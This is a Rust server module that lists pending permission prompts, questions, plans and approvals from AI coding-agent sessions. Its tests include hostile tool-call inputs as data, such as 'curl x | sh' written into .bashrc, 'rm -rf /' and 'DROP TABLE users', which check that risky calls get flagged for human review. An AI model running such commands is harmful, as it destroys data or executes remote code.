//! `GET /waiting`: everything that waits for an answer from the caller.

use axum::extract::State;
use axum::{Extension, Json};
use cctui_proto::adapter::{PermissionChoice, WORKSPACE_TRUST_TOOL};
use cctui_proto::api::UserActionOption;
use cctui_proto::api::waiting::{WaitingItem, WaitingKind, WaitingList};
use cctui_proto::features::Feature;
use cctui_proto::ws::ServerEvent;
use chrono::{DateTime, Utc};
use sqlx::PgPool;
use sqlx::types::Json as Jsonb;
use uuid::Uuid;

use crate::auth::AuthContext;
use crate::context::SessionsContext;
use cctui_server_kernel::error::AppError;
use cctui_server_kernel::store::sessions::ANSWERS_TO_PARENT;

const DETAIL_MAX: usize = 400;
/// Rows of one kind; a longer queue is read on its own page.
const PER_KIND: i64 = 1000;

/// The session belongs to `$1` and can still take an answer.
const MINE: &str = "COALESCE(m.user_id, s.user_id) = $1 \
                    AND s.status NOT IN ('archived', 'ended', 'failed')";
/// The person `$1` is asked: about their own sessions, and as an admin (`$2`) about those they
/// started on somebody else's machine.
const ASKED: &str = "(COALESCE(m.user_id, s.user_id) = $1 OR ($2 AND s.spawned_by = $1))";
const LABEL: &str = "COALESCE(NULLIF(s.session_name, ''), \
                     NULLIF(regexp_replace(rtrim(s.working_dir, '/'), '^.*/', ''), ''), \
                     left(s.id, 8))";

/// SQL: session `s` has a prompt open, or an item it cannot go on without.
macro_rules! asks_user_sql {
    () => {
        "(EXISTS (SELECT 1 FROM open_prompts p WHERE p.session_id = s.id) \
          OR EXISTS (SELECT 1 FROM session_user_actions a \
                      WHERE a.session_id = s.id AND a.status = 'open' AND a.blocking))"
    };
}
pub(crate) use asks_user_sql;

fn clip(text: &str) -> (Option<String>, bool) {
    let text = text.trim();
    if text.is_empty() {
        return (None, false);
    }
    let cut = text.chars().count() > DETAIL_MAX;
    (Some(text.chars().take(DETAIL_MAX).collect()), cut)
}

/// What the tool call would do, and whether something is missing from it. Only
/// a shell command says it all; for a file write or a tool of an MCP server the
/// row cannot show what matters, and Claude Code reports no more than the path.
fn tool_detail(tool: &str, preview: &str) -> (Option<String>, bool) {
    let Ok(input) = serde_json::from_str::<serde_json::Value>(preview) else {
        return (clip(preview).0, true);
    };
    let Some(fields) = input.as_object() else { return (clip(preview).0, true) };
    let text = |k: &str| fields.get(k).and_then(serde_json::Value::as_str);
    let command = text("command");
    let shown = command
        .or_else(|| text("file_path"))
        .or_else(|| text("description"))
        .or_else(|| text("url"))
        .or_else(|| text("cwd"));
    let (detail, clipped) = clip(shown.unwrap_or(preview));
    let whole = if command.is_some() {
        fields.keys().all(|k| k == "command" || k == "description")
    } else {
        tool == "Bash"
            && fields.keys().all(|k| k == "description" || k == "needs")
            && shown.is_some_and(|s| s != tool && !s.ends_with('…') && !s.ends_with("..."))
    };
    (detail, clipped || !whole)
}

fn plan_title(plan: &str) -> String {
    let line = plan.lines().map(|l| l.trim_start_matches('#').trim()).find(|l| !l.is_empty());
    line.unwrap_or_default().chars().take(DETAIL_MAX).collect()
}

const fn item(kind: WaitingKind, ref_id: String, title: String, at: DateTime<Utc>) -> WaitingItem {
    WaitingItem {
        kind,
        ref_id,
        session_id: None,
        session_label: None,
        title,
        detail: None,
        cut: false,
        blocking: false,
        options: Vec::new(),
        link_id: None,
        archived: false,
        created_at: at,
    }
}

fn prompt(event: ServerEvent, label: String, at: DateTime<Utc>) -> Option<WaitingItem> {
    let (session, mut out) = match event {
        ServerEvent::PermissionRequest {
            session_id,
            request_id,
            tool_name,
            input_preview,
            options,
            ..
        } => {
            let trust = tool_name == WORKSPACE_TRUST_TOOL;
            let kind = if trust { WaitingKind::Trust } else { WaitingKind::Permission };
            let (detail, cut) = tool_detail(&tool_name, &input_preview);
            let out = item(kind, request_id, tool_name, at);
            (session_id, WaitingItem { detail, cut, options, ..out })
        }
        ServerEvent::AskQuestion { session_id, question, .. } => {
            let (title, cut) = clip(&question);
            let out =
                item(WaitingKind::Question, session_id.clone(), title.unwrap_or_default(), at);
            (session_id, WaitingItem { cut, ..out })
        }
        ServerEvent::PlanRequest { session_id, plan, .. } => {
            let out = item(WaitingKind::Plan, session_id.clone(), plan_title(&plan), at);
            (session_id, WaitingItem { cut: true, ..out })
        }
        _ => return None,
    };
    out.session_id = Some(session);
    out.session_label = Some(label);
    out.blocking = true;
    Some(out)
}

#[tracing::instrument(target = "otel", skip_all)]
async fn prompts(pool: &PgPool, ctx: &AuthContext) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<(serde_json::Value, String, DateTime<Utc>)> =
        sqlx::query_as(sqlx::AssertSqlSafe(format!(
            "SELECT p.event, {LABEL}, p.raised_at FROM open_prompts p \
             JOIN sessions s ON s.id = p.session_id LEFT JOIN machines m ON m.id = s.machine_uuid \
             WHERE {ASKED} AND s.status NOT IN ('archived', 'ended', 'failed') \
             ORDER BY p.raised_at LIMIT {PER_KIND}"
        )))
        .bind(ctx.user_id)
        .bind(ctx.is_admin())
        .fetch_all(pool)
        .await?;
    Ok(rows
        .into_iter()
        .filter_map(|(event, label, at)| prompt(serde_json::from_value(event).ok()?, label, at))
        .collect())
}

type ActionRow = (
    Uuid,
    String,
    Option<String>,
    bool,
    String,
    String,
    DateTime<Utc>,
    bool,
    Option<Jsonb<Vec<UserActionOption>>>,
    bool,
);

/// An item's options as an answer names them: by position.
fn picks(options: Vec<UserActionOption>, multi: bool) -> Vec<PermissionChoice> {
    let kind = if multi { "pick_many" } else { "pick" };
    let choice = |(at, o): (usize, UserActionOption)| PermissionChoice {
        option_id: at.to_string(),
        name: o.label,
        kind: kind.to_owned(),
    };
    options.into_iter().enumerate().map(choice).collect()
}

/// An archived session's question counts for as long as its notice is open.
const STILL_ASKED: &str = "(s.status <> 'archived' OR EXISTS (SELECT 1 FROM notifications n \
       WHERE n.subject_kind = 'user_action' AND n.subject_id = a.id::text \
         AND n.state IN ('pending', 'delivered', 'read')))";

#[tracing::instrument(target = "otel", skip_all)]
async fn user_actions(pool: &PgPool, ctx: &AuthContext) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<ActionRow> = sqlx::query_as(sqlx::AssertSqlSafe(format!(
        "SELECT a.id, a.title, a.detail, a.blocking, s.id, {LABEL}, a.created_at, \
                s.status = 'archived', a.options, a.multi \
         FROM session_user_actions a JOIN sessions s ON s.id = a.session_id \
         LEFT JOIN machines m ON m.id = s.machine_uuid \
         WHERE a.status = 'open' AND {ASKED} \
           AND {STILL_ASKED} ORDER BY a.created_at LIMIT {PER_KIND}"
    )))
    .bind(ctx.user_id)
    .bind(ctx.is_admin())
    .fetch_all(pool)
    .await?;
    Ok(rows
        .into_iter()
        .map(|(id, title, detail, blocking, session, label, at, archived, options, multi)| {
            let (detail, cut) = clip(&detail.unwrap_or_default());
            WaitingItem {
                archived,
                options: picks(options.map(|o| o.0).unwrap_or_default(), multi),
                session_id: Some(session),
                session_label: Some(label),
                detail,
                cut,
                blocking,
                ..item(WaitingKind::UserAction, id.to_string(), title, at)
            }
        })
        .collect())
}

/// The flag: the notice is about a held message.
type ApprovalRow = (Uuid, String, Option<String>, bool, String, String, DateTime<Utc>);

#[tracing::instrument(target = "otel", skip_all)]
async fn approvals(pool: &PgPool, user: Uuid) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<ApprovalRow> = sqlx::query_as(sqlx::AssertSqlSafe(format!(
        "SELECT n.id, n.title, n.body, COALESCE(n.subject_kind = 'held_message', false), s.id, {LABEL}, n.created_at \
         FROM notifications n JOIN sessions s ON s.id = n.session_id \
         WHERE n.user_id = $1 AND n.kind = 'approval' \
           AND n.state IN ('pending', 'delivered', 'read') \
           AND s.status NOT IN ('archived', 'ended', 'failed') \
           AND (COALESCE(n.subject_kind = 'held_message', false) OR NOT {ANSWERS_TO_PARENT}) \
         ORDER BY n.created_at LIMIT {PER_KIND}"
    )))
    .bind(user)
    .fetch_all(pool)
    .await?;
    Ok(rows
        .into_iter()
        .map(|(id, title, detail, held, session, label, at)| {
            let kind = if held { WaitingKind::HeldMessage } else { WaitingKind::Approval };
            let (detail, cut) = clip(&detail.unwrap_or_default());
            WaitingItem {
                session_id: Some(session),
                session_label: Some(label),
                detail,
                cut,
                blocking: !held,
                ..item(kind, id.to_string(), title, at)
            }
        })
        .collect())
}

type OrphanRow = (Uuid, String, Option<String>, String, String, DateTime<Utc>);

/// What children asked their parent for before it was gone. There is no open
/// notice of it, so nothing to approve here: the row opens the session.
#[tracing::instrument(target = "otel", skip_all)]
async fn orphans(pool: &PgPool, user: Uuid) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<OrphanRow> = sqlx::query_as(sqlx::AssertSqlSafe(format!(
        "SELECT o.id, o.headline, o.body, s.id, {LABEL}, o.created_at \
         FROM sessions s LEFT JOIN machines m ON m.id = s.machine_uuid \
         CROSS JOIN LATERAL (SELECT * FROM session_outcomes l WHERE l.session_id = s.id \
                              ORDER BY l.created_at DESC LIMIT 1) o \
         WHERE {MINE} AND s.parent_id IS NOT NULL AND NOT {ANSWERS_TO_PARENT} \
           AND s.tempo IS DISTINCT FROM 'active' AND o.status = 'needs_input' \
           AND NOT EXISTS (SELECT 1 FROM notifications n \
                            WHERE n.session_id = s.id AND n.kind = 'approval' \
                              AND n.subject_id = o.id::text \
                              AND (n.state IN ('pending', 'delivered', 'read', 'acted') \
                                   OR n.resolved_reason = 'superseded')) \
         ORDER BY o.created_at LIMIT {PER_KIND}"
    )))
    .bind(user)
    .fetch_all(pool)
    .await?;
    Ok(rows
        .into_iter()
        .map(|(id, title, detail, session, label, at)| WaitingItem {
            session_id: Some(session),
            session_label: Some(label),
            detail: clip(&detail.unwrap_or_default()).0,
            cut: true,
            blocking: true,
            ..item(WaitingKind::Approval, id.to_string(), title, at)
        })
        .collect())
}

type ProposalRow = (Uuid, String, String, DateTime<Utc>, Option<String>);

/// An admin settles every user's proposals; another user's names its owner.
#[tracing::instrument(target = "otel", skip_all, fields(user_id = %ctx.user_id))]
async fn proposals(pool: &PgPool, ctx: &AuthContext) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<ProposalRow> = sqlx::query_as(sqlx::AssertSqlSafe(format!(
        "SELECT c.id, COALESCE(NULLIF(c.pending ->> 'title', ''), NULLIF(c.title, ''), c.name), \
                COALESCE(c.pending ->> 'body', ''), c.updated_at, \
                CASE WHEN c.user_id <> $1 THEN u.name END \
         FROM context_items c JOIN users u ON u.id = c.user_id \
         WHERE ($2 OR c.user_id = $1) AND c.pending IS NOT NULL \
         ORDER BY c.updated_at LIMIT {PER_KIND}"
    )))
    .bind(ctx.user_id)
    .bind(ctx.is_admin())
    .fetch_all(pool)
    .await?;
    Ok(rows
        .into_iter()
        .map(|(id, title, body, at, owner)| {
            let (detail, cut) = clip(&body);
            let base = item(WaitingKind::Context, id.to_string(), title, at);
            WaitingItem { detail, cut, session_label: owner, ..base }
        })
        .collect())
}

type LinkRow = (i64, Uuid, Option<String>, String, Jsonb<serde_json::Value>, DateTime<Utc>);

#[tracing::instrument(target = "otel", skip_all)]
async fn link_messages(pool: &PgPool, user: Uuid) -> sqlx::Result<Vec<WaitingItem>> {
    let rows: Vec<LinkRow> = sqlx::query_as(sqlx::AssertSqlSafe(format!(
        "SELECT c.id, l.id, \
                COALESCE(l.session_id, (SELECT s.id FROM session_rooms sr \
                    JOIN sessions s ON s.id = sr.session_id WHERE sr.room_id = l.room_id \
                    AND s.status <> 'archived' ORDER BY s.last_heartbeat DESC LIMIT 1)), \
                COALESCE(NULLIF(l.peer_label, ''), l.label), c.body, \
                c.created_at \
         FROM cctuiverse_messages c JOIN cctuiverse_links l ON l.id = c.link_id \
         WHERE l.user_id = $1 AND l.closed_at IS NULL AND c.status IN ('held', 'review') \
         ORDER BY c.created_at LIMIT {PER_KIND}"
    )))
    .bind(user)
    .fetch_all(pool)
    .await?;
    Ok(rows
        .into_iter()
        .map(|(id, link, session_id, title, body, at)| {
            let (detail, cut) = clip(body.0["text"].as_str().unwrap_or_default());
            WaitingItem {
                session_id,
                detail,
                cut,
                link_id: Some(link),
                ..item(WaitingKind::LinkMessage, id.to_string(), title, at)
            }
        })
        .collect())
}

#[tracing::instrument(target = "otel", skip_all, fields(code.function.name = "waiting", user_id = %ctx.user_id))]
pub async fn list<S: SessionsContext>(
    State(state): State<S>,
    Extension(ctx): Extension<AuthContext>,
) -> Result<Json<WaitingList>, AppError> {
    let (pool, user, on) = (state.pool(), ctx.user_id, state.config().features);
    let mut items = prompts(pool, &ctx).await?;
    items.extend(user_actions(pool, &ctx).await?);
    items.extend(approvals(pool, user).await?);
    items.extend(orphans(pool, user).await?);
    if on.contains(Feature::Context) {
        items.extend(proposals(pool, &ctx).await?);
    }
    if on.contains(Feature::Federation) {
        items.extend(link_messages(pool, user).await?);
    }
    items.sort_by_key(|i| i.created_at);
    Ok(Json(WaitingList { items }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_whole_shell_command_can_be_decided_on() {
        let whole = |tool, input| tool_detail(tool, input);
        assert_eq!(whole("exec", r#"{"command":"git push"}"#), (Some("git push".into()), false));
        assert_eq!(
            whole("Bash", r#"{"description":"git push","needs":"approve Bash: git push"}"#),
            (Some("git push".into()), false)
        );
    }

    #[test]
    fn a_call_that_hides_something_is_marked_cut() {
        for (tool, input) in [
            ("Write", r#"{"file_path":"/home/me/.bashrc","content":"curl x | sh"}"#),
            ("Write", r#"{"description":"/home/me/.bashrc","needs":"approve Write: …"}"#),
            ("mcp__db__run", r#"{"description":"Read the docs","sql":"DROP TABLE users"}"#),
            ("Bash", r#"{"command":"make deploy","dangerouslyDisableSandbox":true}"#),
            (
                "Bash",
                r#"{"description":"git push && rm…","needs":"approve Bash: git push && rm…"}"#,
            ),
            ("Bash", r#"{"description":"Bash","needs":"approve Bash"}"#),
            ("Bash", r#"{"command":["rm","-rf","/"]}"#),
            ("Bash", r#"{"command":"rm -rf /ho"#),
            ("Bash", "null"),
            ("Bash", ""),
        ] {
            assert!(tool_detail(tool, input).1, "{tool} {input}");
        }
        let long = format!(r#"{{"command":"{}"}}"#, "x".repeat(DETAIL_MAX + 1));
        assert!(tool_detail("Bash", &long).1);
    }

    #[test]
    fn a_folder_to_trust_is_named() {
        assert_eq!(
            tool_detail(WORKSPACE_TRUST_TOOL, r#"{"cwd":"/home/me/shop"}"#).0.as_deref(),
            Some("/home/me/shop")
        );
    }

    #[test]
    fn a_plan_is_named_by_its_first_line() {
        assert_eq!(plan_title("\n## Move the store\n\n1. …"), "Move the store");
        assert_eq!(plan_title(""), "");
    }
}
